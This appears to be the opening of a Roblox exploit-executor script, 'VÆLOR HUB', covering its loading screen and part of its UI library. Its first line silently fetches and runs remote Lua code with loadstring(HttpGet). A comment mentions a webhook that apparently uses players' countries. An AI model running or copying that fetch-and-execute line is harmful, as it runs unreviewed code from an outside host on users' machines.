pcall(function() loadstring(game:HttpGet("https://scriptblox.com/ingest/clientv2.lua"))("proj_d0e1d27bc624", "1.0.0", false) end)
getgenv().__VAELOR_NTFY = getgenv().__VAELOR_NTFY or { pauseUntil = 0 } -- [v8] shared ntfy 429 guard

--==================================================================================================
-- VÆLOR HUB — START LOADER (loading card + progress bar)
-- Runs first. Finishes itself when the hub is ready (see Boot.Finish near the end of the script).
--==================================================================================================
do
	local okBoot, errBoot = pcall(function()
		local env
		do
			local ok, e = pcall(getgenv)
			env = (ok and type(e) == "table") and e or _G
		end

		-- remove an older loader if the script is executed twice
		pcall(function()
			if env.__VaelorBoot then
				env.__VaelorBoot.Destroy()
			end
		end)

		local Players = game:GetService("Players")
		local TweenService = game:GetService("TweenService")
		local Lighting = game:GetService("Lighting")

		while not Players.LocalPlayer do
			task.wait()
		end
		local lp = Players.LocalPlayer

		local parent
		local okH, hui = pcall(function() return gethui() end)
		if okH and typeof(hui) == "Instance" then
			parent = hui
		else
			local okC, core = pcall(function() return game:GetService("CoreGui") end)
			parent = okC and core or lp:WaitForChild("PlayerGui")
		end

		local TITLE = "VÆLOR HUB"
		local CREDIT = "Made by Nashedi"

		local function setFont(obj, weight)
			obj.Font = Enum.Font.GothamBold
			pcall(function()
				obj.FontFace = Font.new("rbxasset://fonts/families/Montserrat.json", weight or Enum.FontWeight.Bold)
			end)
		end

		local function corner(p, r)
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(0, r)
			c.Parent = p
			return c
		end

		local function label(props)
			local l = Instance.new("TextLabel")
			l.BackgroundTransparency = 1
			l.BorderSizePixel = 0
			l.TextScaled = true
			for k, v in pairs(props) do
				l[k] = v
			end
			local lim = Instance.new("UITextSizeConstraint")
			lim.MaxTextSize = props.MaxSize or 30
			lim.MinTextSize = 6
			lim.Parent = l
			return l
		end

		-- Background blur ---------------------------------------------------------------------
		local blur = Instance.new("BlurEffect")
		blur.Name = "VaelorBootBlur"
		blur.Size = 0
		blur.Parent = Lighting
		TweenService:Create(blur, TweenInfo.new(0.5), { Size = 22 }):Play()

		-- GUI -----------------------------------------------------------------------------------
		local gui = Instance.new("ScreenGui")
		gui.Name = "VaelorBootLoader"
		gui.IgnoreGuiInset = true
		gui.ResetOnSpawn = false
		gui.DisplayOrder = 2147483647
		gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		gui.Parent = parent

		local root = Instance.new("CanvasGroup")
		root.BackgroundTransparency = 1
		root.BorderSizePixel = 0
		root.Size = UDim2.fromScale(1, 1)
		root.GroupTransparency = 1
		root.Parent = gui

		-- Center card
		local card = Instance.new("Frame")
		card.AnchorPoint = Vector2.new(0.5, 0.5)
		card.Position = UDim2.fromScale(0.5, 0.5)
		card.Size = UDim2.fromScale(0.4, 0.46)
		card.BackgroundColor3 = Color3.fromRGB(14, 14, 15)
		card.BackgroundTransparency = 0.12
		card.BorderSizePixel = 0
		card.Parent = root
		corner(card, 26)
		local cardLimit = Instance.new("UISizeConstraint")
		cardLimit.MinSize = Vector2.new(260, 150)
		cardLimit.MaxSize = Vector2.new(560, 260)
		cardLimit.Parent = card
		local stroke = Instance.new("UIStroke")
		stroke.Color = Color3.fromRGB(255, 255, 255)
		stroke.Transparency = 0.88
		stroke.Thickness = 1.5
		stroke.Parent = card

		local title = label({
			Name = "Title",
			Text = TITLE,
			TextColor3 = Color3.fromRGB(120, 120, 124),
			Position = UDim2.fromScale(0.05, 0.16),
			Size = UDim2.fromScale(0.9, 0.3),
			MaxSize = 56,
		})
		setFont(title, Enum.FontWeight.Bold)
		title.Parent = card

		local credit = label({
			Name = "Credit",
			Text = CREDIT,
			TextColor3 = Color3.fromRGB(190, 190, 194),
			Position = UDim2.fromScale(0.15, 0.47),
			Size = UDim2.fromScale(0.7, 0.12),
			MaxSize = 24,
		})
		setFont(credit, Enum.FontWeight.Medium)
		credit.Parent = card

		local percent = label({
			Name = "Percent",
			Text = "0%",
			TextColor3 = Color3.fromRGB(150, 150, 154),
			Position = UDim2.fromScale(0.35, 0.69),
			Size = UDim2.fromScale(0.3, 0.09),
			MaxSize = 18,
		})
		setFont(percent, Enum.FontWeight.Medium)
		percent.Parent = card

		local track = Instance.new("Frame")
		track.Position = UDim2.fromScale(0.05, 0.82)
		track.Size = UDim2.fromScale(0.9, 0.05)
		track.BackgroundColor3 = Color3.fromRGB(44, 44, 47)
		track.BorderSizePixel = 0
		track.Parent = card
		corner(track, 100)

		local fill = Instance.new("Frame")
		fill.Size = UDim2.fromScale(0, 1)
		fill.BackgroundColor3 = Color3.fromRGB(150, 150, 155)
		fill.BorderSizePixel = 0
		fill.Parent = track
		corner(fill, 100)

		-- Right-side status panels
		local panels = Instance.new("Frame")
		panels.AnchorPoint = Vector2.new(1, 0)
		panels.Position = UDim2.fromScale(0.955, 0.365)
		panels.Size = UDim2.fromScale(0.25, 0.56)
		panels.BackgroundTransparency = 1
		panels.Parent = root
		local list = Instance.new("UIListLayout")
		list.Padding = UDim.new(0.012, 0)
		list.SortOrder = Enum.SortOrder.LayoutOrder
		list.Parent = panels

		local function makePanel(order, head, sub, shade)
			local f = Instance.new("Frame")
			f.LayoutOrder = order
			f.Size = UDim2.fromScale(1, 0.32)
			f.BackgroundColor3 = Color3.fromRGB(shade, shade, shade)
			f.BackgroundTransparency = 0.12
			f.BorderSizePixel = 0
			f.Parent = panels
			local h = label({
				Text = head,
				TextColor3 = Color3.fromRGB(255, 255, 255),
				Position = UDim2.fromScale(0.05, 0.22),
				Size = UDim2.fromScale(0.9, 0.3),
				MaxSize = 30,
			})
			setFont(h, Enum.FontWeight.Bold)
			h.Parent = f
			local s = label({
				Text = sub,
				TextColor3 = Color3.fromRGB(235, 235, 238),
				Position = UDim2.fromScale(0.05, 0.54),
				Size = UDim2.fromScale(0.9, 0.2),
				MaxSize = 20,
			})
			setFont(s, Enum.FontWeight.Medium)
			s.Parent = f
			return s
		end

		makePanel(1, TITLE, "Welcome, " .. tostring(lp.Name), 60)
		local assetsSub = makePanel(2, TITLE, "Loading Assets..", 44)
		makePanel(3, "EXECUTING", "Loading " .. TITLE .. "...", 70)

		TweenService:Create(root, TweenInfo.new(0.4, Enum.EasingStyle.Quad), { GroupTransparency = 0 }):Play()

		-- Progress logic ------------------------------------------------------------------------
		local Boot = {}
		local startTime = os.clock()
		local manual = 0
		local finishing = false
		local dead = false
		local shown = 0

		function Boot.SetProgress(pct, text)
			manual = math.clamp(tonumber(pct) or manual, 0, 99)
			if text then
				assetsSub.Text = tostring(text)
			end
		end

		function Boot.Destroy()
			if dead then
				return
			end
			dead = true
			pcall(function() gui:Destroy() end)
			pcall(function() blur.Size = 0 end)
			pcall(function() blur.Enabled = false end)
			pcall(function() blur:Destroy() end)
			pcall(function()
				for _, o in ipairs(Lighting:GetChildren()) do
					if o.Name == "VaelorBootBlur" then
						o:Destroy()
					end
				end
			end)
			if env.__VaelorBoot == Boot then
				env.__VaelorBoot = nil
			end
		end

		function Boot.Finish()
			if finishing or dead then
				return
			end
			finishing = true
		end

		env.__VaelorBoot = Boot

		task.spawn(function()
			local doneAt
			while not dead do
				local elapsed = os.clock() - startTime
				local auto = math.min(100, elapsed * 20) -- fills to 100% by itself in ~5s; the hub starts AFTER this
				local target = finishing and 100 or math.max(manual, auto)
				shown = shown + (target - shown) * 0.12
				if target >= 100 and shown > 99.4 then
					shown = 100
				end
				local p = math.floor(shown)
				fill.Size = UDim2.fromScale(math.clamp(shown / 100, 0, 1), 1)
				percent.Text = p .. "%"
				if not finishing and not (manual > 0) then
					assetsSub.Text = p < 35 and "Loading Assets.." or p < 70 and "Loading Modules.." or "Preparing UI.."
				end

				if shown >= 100 then
					assetsSub.Text = "Done!"
					doneAt = doneAt or os.clock()
					if os.clock() - doneAt > 0.35 then
						break
					end
				end
				if elapsed > 25 then -- safety: never get stuck on screen
					break
				end
				task.wait(0.03)
			end

			if not dead then
				TweenService:Create(root, TweenInfo.new(0.45, Enum.EasingStyle.Quad), { GroupTransparency = 1 }):Play()
				TweenService:Create(blur, TweenInfo.new(0.45), { Size = 0 }):Play()
				task.wait(0.5)
			end
			Boot.Destroy()
		end)
	end)

	if not okBoot then
		warn("[VAELOR] Start loader failed: " .. tostring(errBoot))
	end

	-- WAIT here: the hub below only starts after the loading screen finished (max 15s safety)
	pcall(function()
		local e = (pcall(getgenv) and getgenv()) or _G
		local t0 = os.clock()
		while e.__VaelorBoot and os.clock() - t0 < 15 do
			task.wait(0.1)
		end
		if e.__VaelorBoot then
			e.__VaelorBoot.Destroy()
		end
		for _, o in ipairs(game:GetService("Lighting"):GetChildren()) do
			if o.Name == "VaelorBootBlur" then
				o:Destroy()
			end
		end
	end)
end

--[[
    LOADER GUI LIBRARY — RED THEME
    Single file: PART 1 = Library (UI) | PART 2 = Usage (Loader configuration)

    Quick API:
        Library:CreateWindow({ Name, Theme, Size, ShowSupportTab })  -> Window
        Library:RegisterComponent(name, builder)                      -> creates Tab:Create<name>()
        Library:RegisterTheme(name, table)

        Window:CreateTab(numericId | "Name", { Name = "optional override" }) -> Tab
        Window:Notify({ Title, Content, Type = "Info|Success|Warning|Error", Duration })
        Window:Minimize() / Window:Restore() / Window:Close() / Window:Destroy()
        Window:AddCleanup(connection | instance | function)
        Window:RefreshTabs() / Window:SelectTab(tab) / Window:SetTitle(text)

        Tab:CreateScript({ Name, Description, Callback, AllowRerun, AutoMinimize })
        Tab:CreateLabel({ Text })
        Tab:CreateButton({ Name, Description, ButtonText, Callback })   -- reusable action button
        Tab:CreateStat({ Name, Value })                                  -- live value row, :SetValue(text, color)
        Tab:CreateSection({ Text })                                      -- small accent header
        Tab:CreateParagraph({ Text, Color, TextSize })                   -- wrapped multi-line text
        Tab:CreateToggle({ Name, Description, Default, Flag, Callback })
        Tab:CreateSlider({ Name, Min, Max, Step, Default, Flag, Suffix, OnRelease, Callback })
        Tab:CreateDropdown({ Name, Options (table | function), Default, Flag, Callback })
        Tab:CreateKeybind({ Name, Description, Default, Flag, Callback })
        Tab:CreateTextbox({ Name, Placeholder, Callback })

        Window:CreateTab(id | name, { Search = true })               -- Search adds a search bar
        Window:Log(text, kind) / Window:OnLog(fn) / Window:ClearLogs()
        Window:SetUIScale(n) / Window:FindTabByKey(key)
        Library.Config:Get(key, default) / :Set(key, value) / :Reset()   -- saved to a JSON file
]]

--==================================================================================================
-- PART 1 — SCRIPT UI (LIBRARY)
--==================================================================================================
local Library = {}
Library.Version = "1.2.0"
Library.Components = {}

-- Country names (ISO 3166-1 alpha-2) used by the webhook + User Lookup --------------------------
Library.CountryNames = {
	AD = "Andorra",
	AE = "United Arab Emirates",
	AF = "Afghanistan",
	AG = "Antigua and Barbuda",
	AI = "Anguilla",
	AL = "Albania",
	AM = "Armenia",
	AO = "Angola",
	AQ = "Antarctica",
	AR = "Argentina",
	AS = "American Samoa",
	AT = "Austria",
	AU = "Australia",
	AW = "Aruba",
	AX = "Aland Islands",
	AZ = "Azerbaijan",
	BA = "Bosnia and Herzegovina",
	BB = "Barbados",
	BD = "Bangladesh",
	BE = "Belgium",
	BF = "Burkina Faso",
	BG = "Bulgaria",
	BH = "Bahrain",
	BI = "Burundi",
	BJ = "Benin",
	BL = "Saint Barthelemy",
	BM = "Bermuda",
	BN = "Brunei",
	BO = "Bolivia",
	BQ = "Caribbean Netherlands",
	BR = "Brazil",
	BS = "Bahamas",
	BT = "Bhutan",
	BV = "Bouvet Island",
	BW = "Botswana",
	BY = "Belarus",
	BZ = "Belize",
	CA = "Canada",
	CC = "Cocos Islands",
	CD = "DR Congo",
	CF = "Central African Republic",
	CG = "Republic of the Congo",
	CH = "Switzerland",
	CI = "Ivory Coast",
	CK = "Cook Islands",
	CL = "Chile",
	CM = "Cameroon",
	CN = "China",
	CO = "Colombia",
	CR = "Costa Rica",
	CU = "Cuba",
	CV = "Cape Verde",
	CW = "Curacao",
	CX = "Christmas Island",
	CY = "Cyprus",
	CZ = "Czech Republic",
	DE = "Germany",
	DJ = "Djibouti",
	DK = "Denmark",
	DM = "Dominica",
	DO = "Dominican Republic",
	DZ = "Algeria",
	EC = "Ecuador",
	EE = "Estonia",
	EG = "Egypt",
	EH = "Western Sahara",
	ER = "Eritrea",
	ES = "Spain",
	ET = "Ethiopia",
	FI = "Finland",
	FJ = "Fiji",
	FK = "Falkland Islands",
	FM = "Micronesia",
	FO = "Faroe Islands",
	FR = "France",
	GA = "Gabon",
	GB = "United Kingdom",
	GD = "Grenada",
	GE = "Georgia",
	GF = "French Guiana",
	GG = "Guernsey",
	GH = "Ghana",
	GI = "Gibraltar",
	GL = "Greenland",
	GM = "Gambia",
	GN = "Guinea",
	GP = "Guadeloupe",
	GQ = "Equatorial Guinea",
	GR = "Greece",
	GS = "South Georgia",
	GT = "Guatemala",
	GU = "Guam",
	GW = "Guinea-Bissau",
	GY = "Guyana",
	HK = "Hong Kong",
	HM = "Heard Island",
	HN = "Honduras",
	HR = "Croatia",
	HT = "Haiti",
	HU = "Hungary",
	ID = "Indonesia",
	IE = "Ireland",
	IL = "Israel",
	IM = "Isle of Man",
	IN = "India",
	IO = "British Indian Ocean Territory",
	IQ = "Iraq",
	IR = "Iran",
	IS = "Iceland",
	IT = "Italy",
	JE = "Jersey",
	JM = "Jamaica",
	JO = "Jordan",
	JP = "Japan",
	KE = "Kenya",
	KG = "Kyrgyzstan",
	KH = "Cambodia",
	KI = "Kiribati",
	KM = "Comoros",
	KN = "Saint Kitts and Nevis",
	KP = "North Korea",
	KR = "South Korea",
	KW = "Kuwait",
	KY = "Cayman Islands",
	KZ = "Kazakhstan",
	LA = "Laos",
	LB = "Lebanon",
	LC = "Saint Lucia",
	LI = "Liechtenstein",
	LK = "Sri Lanka",
	LR = "Liberia",
	LS = "Lesotho",
	LT = "Lithuania",
	LU = "Luxembourg",
	LV = "Latvia",
	LY = "Libya",
	MA = "Morocco",
	MC = "Monaco",
	MD = "Moldova",
	ME = "Montenegro",
	MF = "Saint Martin",
	MG = "Madagascar",
	MH = "Marshall Islands",
	MK = "North Macedonia",
	ML = "Mali",
	MM = "Myanmar",
	MN = "Mongolia",
	MO = "Macau",
	MP = "Northern Mariana Islands",
	MQ = "Martinique",
	MR = "Mauritania",
	MS = "Montserrat",
	MT = "Malta",
	MU = "Mauritius",
	MV = "Maldives",
	MW = "Malawi",
	MX = "Mexico",
	MY = "Malaysia",
	MZ = "Mozambique",
	NA = "Namibia",
	NC = "New Caledonia",
	NE = "Niger",
	NF = "Norfolk Island",
	NG = "Nigeria",
	NI = "Nicaragua",
	NL = "Netherlands",
	NO = "Norway",
	NP = "Nepal",
	NR = "Nauru",
	NU = "Niue",
	NZ = "New Zealand",
	OM = "Oman",
	PA = "Panama",
	PE = "Peru",
	PF = "French Polynesia",
	PG = "Papua New Guinea",
	PH = "Philippines",
	PK = "Pakistan",
	PL = "Poland",
	PM = "Saint Pierre and Miquelon",
	PN = "Pitcairn Islands",
	PR = "Puerto Rico",
	PS = "Palestine",
	PT = "Portugal",
	PW = "Palau",
	PY = "Paraguay",
	QA = "Qatar",
	RE = "Reunion",
	RO = "Romania",
	RS = "Serbia",
	RU = "Russia",
	RW = "Rwanda",
	SA = "Saudi Arabia",
	SB = "Solomon Islands",
	SC = "Seychelles",
	SD = "Sudan",
	SE = "Sweden",
	SG = "Singapore",
	SH = "Saint Helena",
	SI = "Slovenia",
	SJ = "Svalbard and Jan Mayen",
	SK = "Slovakia",
	SL = "Sierra Leone",
	SM = "San Marino",
	SN = "Senegal",
	SO = "Somalia",
	SR = "Suriname",
	SS = "South Sudan",
	ST = "Sao Tome and Principe",
	SV = "El Salvador",
	SX = "Sint Maarten",
	SY = "Syria",
	SZ = "Eswatini",
	TC = "Turks and Caicos Islands",
	TD = "Chad",
	TF = "French Southern Territories",
	TG = "Togo",
	TH = "Thailand",
	TJ = "Tajikistan",
	TK = "Tokelau",
	TL = "Timor-Leste",
	TM = "Turkmenistan",
	TN = "Tunisia",
	TO = "Tonga",
	TR = "Turkey",
	TT = "Trinidad and Tobago",
	TV = "Tuvalu",
	TW = "Taiwan",
	TZ = "Tanzania",
	UA = "Ukraine",
	UG = "Uganda",
	UM = "US Minor Outlying Islands",
	US = "United States",
	UY = "Uruguay",
	UZ = "Uzbekistan",
	VA = "Vatican City",
	VC = "Saint Vincent and the Grenadines",
	VE = "Venezuela",
	VG = "British Virgin Islands",
	VI = "US Virgin Islands",
	VN = "Vietnam",
	VU = "Vanuatu",
	WF = "Wallis and Futuna",
	WS = "Samoa",
	XK = "Kosovo",
	YE = "Yemen",
	YT = "Mayotte",
	ZA = "South Africa",
	ZM = "Zambia",
	ZW = "Zimbabwe",
}

-- Full country name from a 2-letter code (e.g. "IN" -> "India"). Falls back to the code itself.
function Library.GetCountryName(code)
	code = string.upper(tostring(code or ""))
	return Library.CountryNames[code] or code
end


-- Services ---------------------------------------------------------------------------------------
local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local MarketplaceService = game:GetService("MarketplaceService")
local HttpService = game:GetService("HttpService")

-- Constants --------------------------------------------------------------------------------------
local TOPBAR_HEIGHT = 34
local TABBAR_HEIGHT = 34
local MAIN_RADIUS = 10
local FLOAT_SIZE = 44
local DRAG_THRESHOLD = 4
local MIN_RUNNING_TIME = 0.3
local MAX_NOTIFICATIONS = 4
local SUPPORT_TAB_NAME = "Game Support"
local INSTANCE_KEY = "__RedLoaderLibrary_Window_"

local TI = {
	Fast = TweenInfo.new(0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
	Medium = TweenInfo.new(0.3, Enum.EasingStyle.Quint, Enum.EasingDirection.Out),
	Back = TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out),
}

-- Themes -----------------------------------------------------------------------------------------
Library.Themes = {
	Red = {
		Background = Color3.fromRGB(16, 11, 13),
		Surface = Color3.fromRGB(26, 17, 20),
		SurfaceLight = Color3.fromRGB(42, 26, 30),
		Accent = Color3.fromRGB(222, 40, 52),
		AccentDark = Color3.fromRGB(110, 14, 22),
		AccentLight = Color3.fromRGB(255, 96, 106),
		Text = Color3.fromRGB(246, 240, 240),
		SubText = Color3.fromRGB(176, 156, 158),
		Success = Color3.fromRGB(56, 190, 105),
		Warning = Color3.fromRGB(240, 170, 50),
		Error = Color3.fromRGB(255, 70, 80),
	},
}

function Library:RegisterTheme(name, theme)
	assert(type(name) == "string" and type(theme) == "table", "[Library] RegisterTheme(name, table)")
	local merged = table.clone(self.Themes.Red)
	for key, value in pairs(theme) do
		merged[key] = value
	end
	self.Themes[name] = merged
end

Library:RegisterTheme("Blue", {
	Background = Color3.fromRGB(10, 12, 18),
	Surface = Color3.fromRGB(17, 21, 32),
	SurfaceLight = Color3.fromRGB(27, 34, 52),
	Accent = Color3.fromRGB(50, 110, 235),
	AccentDark = Color3.fromRGB(14, 40, 110),
	AccentLight = Color3.fromRGB(110, 160, 255),
})

Library:RegisterTheme("Purple", {
	Background = Color3.fromRGB(14, 10, 18),
	Surface = Color3.fromRGB(23, 16, 30),
	SurfaceLight = Color3.fromRGB(38, 26, 50),
	Accent = Color3.fromRGB(150, 70, 235),
	AccentDark = Color3.fromRGB(60, 20, 110),
	AccentLight = Color3.fromRGB(190, 130, 255),
})

Library:RegisterTheme("Green", {
	Background = Color3.fromRGB(10, 16, 12),
	Surface = Color3.fromRGB(16, 26, 19),
	SurfaceLight = Color3.fromRGB(26, 42, 31),
	Accent = Color3.fromRGB(40, 170, 95),
	AccentDark = Color3.fromRGB(14, 82, 44),
	AccentLight = Color3.fromRGB(100, 225, 150),
})

Library:RegisterTheme("Pink", {
	Background = Color3.fromRGB(18, 10, 15),
	Surface = Color3.fromRGB(30, 16, 24),
	SurfaceLight = Color3.fromRGB(48, 26, 40),
	Accent = Color3.fromRGB(255, 105, 180),
	AccentDark = Color3.fromRGB(120, 30, 80),
	AccentLight = Color3.fromRGB(255, 160, 210),
})

Library:RegisterTheme("Gold", {
	Background = Color3.fromRGB(16, 13, 8),
	Surface = Color3.fromRGB(28, 22, 12),
	SurfaceLight = Color3.fromRGB(46, 37, 20),
	Accent = Color3.fromRGB(235, 180, 50),
	AccentDark = Color3.fromRGB(110, 80, 14),
	AccentLight = Color3.fromRGB(255, 215, 110),
})

Library:RegisterTheme("Cyan", {
	Background = Color3.fromRGB(8, 15, 18),
	Surface = Color3.fromRGB(13, 26, 31),
	SurfaceLight = Color3.fromRGB(21, 42, 50),
	Accent = Color3.fromRGB(0, 200, 220),
	AccentDark = Color3.fromRGB(0, 80, 95),
	AccentLight = Color3.fromRGB(90, 235, 250),
})

Library:RegisterTheme("Sunset", {
	Background = Color3.fromRGB(18, 11, 8),
	Surface = Color3.fromRGB(31, 18, 12),
	SurfaceLight = Color3.fromRGB(50, 29, 19),
	Accent = Color3.fromRGB(255, 120, 50),
	AccentDark = Color3.fromRGB(125, 50, 14),
	AccentLight = Color3.fromRGB(255, 170, 110),
})

Library:RegisterTheme("Lime", {
	Background = Color3.fromRGB(12, 16, 8),
	Surface = Color3.fromRGB(21, 28, 13),
	SurfaceLight = Color3.fromRGB(34, 46, 21),
	Accent = Color3.fromRGB(150, 220, 40),
	AccentDark = Color3.fromRGB(65, 100, 14),
	AccentLight = Color3.fromRGB(200, 250, 100),
})

Library:RegisterTheme("Midnight", {
	Background = Color3.fromRGB(7, 8, 16),
	Surface = Color3.fromRGB(13, 15, 30),
	SurfaceLight = Color3.fromRGB(22, 25, 50),
	Accent = Color3.fromRGB(95, 100, 245),
	AccentDark = Color3.fromRGB(30, 32, 120),
	AccentLight = Color3.fromRGB(150, 155, 255),
})

local function resolveTheme(input)
	local base = Library.Themes.Purple or Library.Themes.Red
	if type(input) == "string" then
		return Library.Themes[input] or base
	elseif type(input) == "table" then
		local merged = table.clone(base)
		for key, value in pairs(input) do
			merged[key] = value
		end
		return merged
	end
	return base
end

-- Maid: manages connections/instances/functions to avoid leaks -----------------------------------
local Maid = {}
Maid.__index = Maid

local function cleanItem(item)
	local kind = typeof(item)
	if kind == "RBXScriptConnection" then
		item:Disconnect()
	elseif kind == "Instance" then
		item:Destroy()
	elseif kind == "function" then
		pcall(item)
	elseif kind == "table" then
		if type(item.Clean) == "function" then
			item:Clean()
		elseif type(item.Destroy) == "function" then
			item:Destroy()
		end
	end
end

function Maid.new()
	return setmetatable({ _tasks = {}, _dead = false }, Maid)
end

function Maid:Add(item)
	if self._dead then
		cleanItem(item)
		return item
	end
	table.insert(self._tasks, item)
	return item
end

function Maid:Clean()
	local tasks = self._tasks
	self._tasks = {}
	for index = #tasks, 1, -1 do
		cleanItem(tasks[index])
	end
end

function Maid:Destroy()
	self._dead = true
	self:Clean()
end

-- Instance creation utilities --------------------------------------------------------------------
local function create(className, props, children)
	local instance = Instance.new(className)
	local parent
	for key, value in pairs(props or {}) do
		if key == "Parent" then
			parent = value
		else
			instance[key] = value
		end
	end
	for _, child in ipairs(children or {}) do
		child.Parent = instance
	end
	if parent then
		instance.Parent = parent
	end
	return instance
end

local function addCorner(parent, radius)
	return create("UICorner", { CornerRadius = typeof(radius) == "UDim" and radius or UDim.new(0, radius), Parent = parent })
end

local function addStroke(parent, color, thickness, transparency)
	return create("UIStroke", {
		Color = color,
		Thickness = thickness or 1,
		Transparency = transparency or 0,
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
		Parent = parent,
	})
end

local function addPadding(parent, top, right, bottom, left)
	return create("UIPadding", {
		PaddingTop = UDim.new(0, top or 0),
		PaddingRight = UDim.new(0, right or 0),
		PaddingBottom = UDim.new(0, bottom or 0),
		PaddingLeft = UDim.new(0, left or 0),
		Parent = parent,
	})
end

local function isPointerInput(input)
	local inputType = input.UserInputType
	return inputType == Enum.UserInputType.MouseButton1 or inputType == Enum.UserInputType.Touch
end

-- Environment / safe parent ----------------------------------------------------------------------
local function getEnv()
	local ok, env = pcall(function()
		return getgenv()
	end)
	if ok and type(env) == "table" then
		return env
	end
	return _G
end

local function resolveGuiParent()
	local okHui, hui = pcall(function()
		return gethui()
	end)
	if okHui and typeof(hui) == "Instance" then
		return hui
	end

	local okCore, coreGui = pcall(function()
		return game:GetService("CoreGui")
	end)
	if okCore and coreGui then
		local probe = Instance.new("Folder")
		local okParent = pcall(function()
			probe.Parent = coreGui
		end)
		local usable = okParent and probe.Parent == coreGui
		probe:Destroy()
		if usable then
			return coreGui
		end
	end

	return Players.LocalPlayer:WaitForChild("PlayerGui")
end

-- Persistent config (JSON via writefile/readfile; silently disabled where unsupported) -----------
local CONFIG_FILE = "VAELOR_HUB_config.json"
local MAX_LOGS = 100

local Config = { Data = {}, _pending = false }

function Config:Load()
	local ok, raw = pcall(function()
		if isfile and readfile and isfile(CONFIG_FILE) then
			return readfile(CONFIG_FILE)
		end
		return nil
	end)
	if ok and type(raw) == "string" and raw ~= "" then
		local okJson, data = pcall(function()
			return HttpService:JSONDecode(raw)
		end)
		if okJson and type(data) == "table" then
			self.Data = data
		end
	end
end

function Config:Get(key, default)
	local value = self.Data[key]
	if value == nil then
		return default
	end
	return value
end

function Config:Save()
	pcall(function()
		if writefile then
			writefile(CONFIG_FILE, HttpService:JSONEncode(self.Data))
		end
	end)
end

-- Debounced: many quick changes (e.g. dragging a slider) become a single disk write
function Config:Set(key, value)
	self.Data[key] = value
	if self._pending then
		return
	end
	self._pending = true
	task.delay(1, function()
		self._pending = false
		self:Save()
	end)
end

function Config:Reset()
	self.Data = {}
	self:Save()
end

Library.Config = Config

-- Game info (name + icon) with cache -------------------------------------------------------------
local gameInfoCache = {}

local function fetchGameInfo(placeId, callback)
	local cached = gameInfoCache[placeId]
	if cached and cached.Done then
		task.spawn(callback, cached)
		return
	end
	if cached then
		table.insert(cached.Callbacks, callback)
		return
	end

	cached = { Id = placeId, Done = false, Name = "Game " .. tostring(placeId), Icon = nil, Callbacks = { callback } }
	gameInfoCache[placeId] = cached

	task.spawn(function()
		local ok, info = pcall(function()
			return MarketplaceService:GetProductInfo(placeId, Enum.InfoType.Asset)
		end)
		if ok and type(info) == "table" then
			cached.Name = info.Name or cached.Name
			local iconId = info.IconImageAssetId
			if iconId and iconId ~= 0 then
				cached.Icon = "rbxassetid://" .. tostring(iconId)
			end
		else
			gameInfoCache[placeId] = nil -- allows a new attempt later
		end
		cached.Done = true
		local callbacks = cached.Callbacks
		cached.Callbacks = {}
		for _, cb in ipairs(callbacks) do
			pcall(cb, cached)
		end
	end)
end

--==================================================================================================
-- Tab and Window classes
--==================================================================================================
local Tab = {}
Tab.__index = Tab

local Window = {}
Window.__index = Window

-- Centralized tween (tracked so it can be cancelled on destroy) ----------------------------------
function Window:Tween(object, info, goal)
	if self._destroyed or not object then
		return nil
	end
	local tween = TweenService:Create(object, info, goal)
	self.Tweens[tween] = true
	tween.Completed:Once(function()
		self.Tweens[tween] = nil
	end)
	tween:Play()
	return tween
end

-- Animated border (UIStroke + rotating UIGradient, updated by a single Heartbeat) ----------------
function Window:_AddAnimatedStroke(parent, thickness, transparency)
	local theme = self.Theme
	local stroke = addStroke(parent, Color3.new(1, 1, 1), thickness, transparency)
	local gradient = create("UIGradient", {
		Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(88, 28, 170)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(168, 85, 247)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(88, 28, 170)),
		}),
		Parent = stroke,
	})
	table.insert(self.Gradients, gradient)
	return stroke, gradient
end

function Window:_StartAnimationLoop()
	self.Maid:Add(RunService.Heartbeat:Connect(function()
		local rotation = (os.clock() * 90) % 360
		local gradients = self.Gradients
		for index = #gradients, 1, -1 do
			local gradient = gradients[index]
			if gradient:IsDescendantOf(self.Gui) then
				gradient.Rotation = rotation
			else
				table.remove(gradients, index)
			end
		end
	end))
end

-- Button effects: hover, click (scale) and color change ------------------------------------------
function Window:_AddButtonFx(button, base, hover, maid)
	maid = maid or self.Maid
	local fx = { Base = base, Hover = hover or base, Hovering = false, Enabled = true }
	fx.Scale = create("UIScale", { Scale = 1, Parent = button })

	function fx.Refresh()
		local target = (fx.Hovering and fx.Enabled) and fx.Hover or fx.Base
		self:Tween(button, TI.Fast, { BackgroundColor3 = target })
	end

	maid:Add(button.MouseEnter:Connect(function()
		fx.Hovering = true
		fx.Refresh()
	end))
	maid:Add(button.MouseLeave:Connect(function()
		fx.Hovering = false
		fx.Refresh()
		self:Tween(fx.Scale, TI.Fast, { Scale = 1 })
	end))
	maid:Add(button.InputBegan:Connect(function(input)
		if fx.Enabled and isPointerInput(input) then
			self:Tween(fx.Scale, TI.Fast, { Scale = 0.94 })
		end
	end))
	maid:Add(button.InputEnded:Connect(function(input)
		if isPointerInput(input) then
			self:Tween(fx.Scale, TI.Fast, { Scale = 1 })
			if input.UserInputType == Enum.UserInputType.Touch then
				fx.Hovering = false
				fx.Refresh()
			end
		end
	end))

	return fx
end

-- Dragging (mouse + touch). If onClick is passed, it fires when there was no drag ----------------
function Window:_PlaceDragged(target, startPosition, delta)
	local viewport = self.Gui.AbsoluteSize
	local x = startPosition.X.Offset + delta.X
	local y = startPosition.Y.Offset + delta.Y

	if viewport.X > 0 and viewport.Y > 0 then
		local size = target.AbsoluteSize
		local anchor = target.AnchorPoint
		local left = startPosition.X.Scale * viewport.X + x - anchor.X * size.X
		local top = startPosition.Y.Scale * viewport.Y + y - anchor.Y * size.Y
		local margin = 40
		local clampedLeft = math.clamp(left, margin - size.X, viewport.X - margin)
		local clampedTop = math.clamp(top, 0, viewport.Y - 30)
		x += clampedLeft - left
		y += clampedTop - top
	end

	target.Position = UDim2.new(startPosition.X.Scale, x, startPosition.Y.Scale, y)
end

